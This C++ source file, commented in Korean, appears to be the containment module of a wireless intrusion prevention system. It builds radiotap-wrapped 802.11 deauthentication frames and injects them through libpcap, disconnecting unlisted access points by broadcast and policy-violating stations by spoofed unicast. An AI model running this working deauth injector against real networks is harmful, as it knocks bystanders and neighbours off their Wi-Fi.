#include "attack/attack.h"
#include "attack/target.h"
#include "common/model.h"
#include "common/allowList.h"
#include "common/dot11.h"
#include "common/mac.h"
#include "hopping/hopping.h"          // currentChannel()
#include "param.h"

#include <glog/logging.h>
#include <pcap/pcap.h>
#include <unistd.h>                   // usleep

#include <atomic>
#include <chrono>
#include <map>
#include <thread>
#include <vector>

namespace attack {
namespace {

std::atomic<bool> g_running{false};
std::thread       g_thread;
pcap_t*           g_pcap = nullptr;

constexpr int kTickMs = 100;          // sweep 간격(튜닝값) — mon1 dwell보다 짧아 채널 머무는 동안 재주입

// ── 분류 ──────────────────────────────────────────────────────────
enum ApClass { CA, EA, OA };
ApClass classifyAp(const Mac& bssid, const AllowList& al) {
    if (al.companyAps.count(bssid))   return CA;
    if (al.exceptionAps.count(bssid)) return EA;
    return OA;
}
bool isCompanySta(const Mac& mac, const AllowList& al) {
    return al.companyStas.count(mac) != 0;
}
// 정책 매트릭스(§5.8): CS→CA허용/EA·OA차단, OS→EA허용/CA·OA차단, OA=누구든 차단
bool shouldBlock(bool isCS, ApClass a) {
    if (a == OA) return true;
    if (isCS)    return a != CA;
    return a != EA;
}

// ── 주입 프레임 = [8B radiotap(present=0)] + [deauth(24B hdr + 2B reason)] ──
#pragma pack(push, 1)
struct InjFrame {
    uint8_t  rtVersion;  uint8_t  rtPad;  uint16_t rtLen;  uint32_t rtPresent;  // 8B radiotap
    Dot11Hdr hdr;        uint16_t reason;                                       // deauth
};
#pragma pack(pop)
typedef InjFrame* PInjFrame;
static_assert(sizeof(InjFrame) == 8 + 24 + 2, "InjFrame: 8B radiotap + 26B deauth");

void sendDeauth(const Mac& a1, const Mac& a2, const Mac& bssid) {
    InjFrame f{};
    f.rtVersion = 0; f.rtPad = 0; f.rtLen = 8; f.rtPresent = 0;   // 8B → capture가 length!=13로 자기배제
    f.hdr.fc       = 0x00C0;          // mgmt(type0) + deauth(subtype12), flags=0 (little-endian)
    f.hdr.duration = 0;
    f.hdr.addr1    = a1;              // 수신자
    f.hdr.addr2    = a2;              // 송신자(spoof)
    f.hdr.addr3    = bssid;           // BSSID
    f.hdr.seq      = 0;
    f.reason       = REASON_CLASS3;   // 정상 reason(7). 자기-마커 아님 — 자기배제는 radiotap 길이가 함
    for (unsigned i = 0; i < _param.burstCycles_; ++i) {
        if (pcap_sendpacket(g_pcap, (const u_char*)&f, sizeof f) != 0)
            LOG(WARNING) << "[attack] sendpacket 실패: " << pcap_geterr(g_pcap);
        usleep(_param.burstIntervalUs_);
    }
}
void injectTarget(const Target& t) {
    if (t.broadcast) sendDeauth(Mac::broadcast(), t.ap, t.ap);        // OA: AP→FF 통째
    else { sendDeauth(t.sta, t.ap, t.ap);                            // unicast 양방향
           sendDeauth(t.ap, t.sta, t.ap); }
}

// ── sweep-once-per-tick ───────────────────────────────────────────
void runLoop() {
    while (g_running.load()) {
        const int    ch = hopping::currentChannel().load();
        AllowListPtr al = currentAllowList();

        // fail-safe: 미로드/빈 목록이면 전부 OA로 오인→전부 deauth 위험 → 공격 skip
        if (!al || (al->companyAps.empty() && al->exceptionAps.empty() && al->companyStas.empty())) {
            std::this_thread::sleep_for(std::chrono::milliseconds(kTickMs));
            continue;
        }

        // ① _apMap 락: 현재 채널 AP들의 {포인터, bssid, class} 복사 → 해제
        //   ★ ap_ 버전 우회: Ap엔 자기 BSSID 필드가 없어, sta.ap_ 포인터로 역매칭하려고
        //     ptr+bssid를 같이 보관한다(Target엔 AP의 MAC이 필요). apBssid_ 교체 시 ptr 제거.
        struct ApInfo { const Ap* ptr; Mac bssid; ApClass cls; };
        std::vector<ApInfo> aps;
        {
            std::lock_guard<std::mutex> lk(_apMap.mtx_);
            for (auto& kv : _apMap)
                if (kv.second.channel_ == ch)
                    aps.push_back({&kv.second, kv.first, classifyAp(kv.first, *al)});
        }

        std::vector<Target> targets;
        struct ApHit { Mac bssid; ApClass cls; };
        std::map<const Ap*, ApHit> apByPtr;            // 비-OA(CA/EA)만 STA별 판정에 사용 (ap_ 포인터 키)
        for (auto& a : aps) {
            if (a.cls == OA) targets.push_back({a.bssid, Mac::broadcast(), true});  // OA=broadcast
            else             apByPtr[a.ptr] = {a.bssid, a.cls};
        }

        // ② _staMap 락: CA/EA AP에 붙은 STA 중 shouldBlock → unicast (락1은 이미 해제됨)
        //   ★ 임시(ap_ 버전): s.ap_ 는 *비교만* — deref 금지(댕글링 가능). apBssid_ 교체 시 우회 제거.
        if (!apByPtr.empty()) {
            std::lock_guard<std::mutex> lk(_staMap.mtx_);
            for (auto& kv : _staMap) {
                const Sta& s = kv.second;
                if (!s.ap_) continue;                          // orphan(ap_==nullptr) → 채널 불명 → 공격 안 함
                auto it = apByPtr.find(s.ap_);
                if (it == apByPtr.end()) continue;             // 이 STA의 AP는 현채널 CA/EA 아님
                if (shouldBlock(isCompanySta(kv.first, *al), it->second.cls))
                    targets.push_back({it->second.bssid, kv.first, false});  // bssid=Target의 AP MAC
            }
        }

        // ③ 락 밖: 주입
        for (auto& t : targets) injectTarget(t);

        std::this_thread::sleep_for(std::chrono::milliseconds(kTickMs));
    }
}

}  // namespace

void start() {
    if (g_running.load()) return;
    if (!_param.block_) { LOG(INFO) << "[attack] block_=false → 탐지전용(주입 안 함)"; return; }

    char errbuf[PCAP_ERRBUF_SIZE] = {0};
    g_pcap = pcap_open_live(_param.monAttack_.c_str(), 800, 0, 100, errbuf);
    if (!g_pcap) { LOG(ERROR) << "[attack] pcap_open_live(" << _param.monAttack_ << ") 실패: " << errbuf
                              << " → 공격 비활성"; return; }

    g_running.store(true);
    g_thread = std::thread(runLoop);
    LOG(INFO) << "[attack] 시작 (iface=" << _param.monAttack_ << ")";
}

void stop() {
    g_running.store(false);
    if (g_thread.joinable()) g_thread.join();
    if (g_pcap) { pcap_close(g_pcap); g_pcap = nullptr; }
}

}  // namespace attack
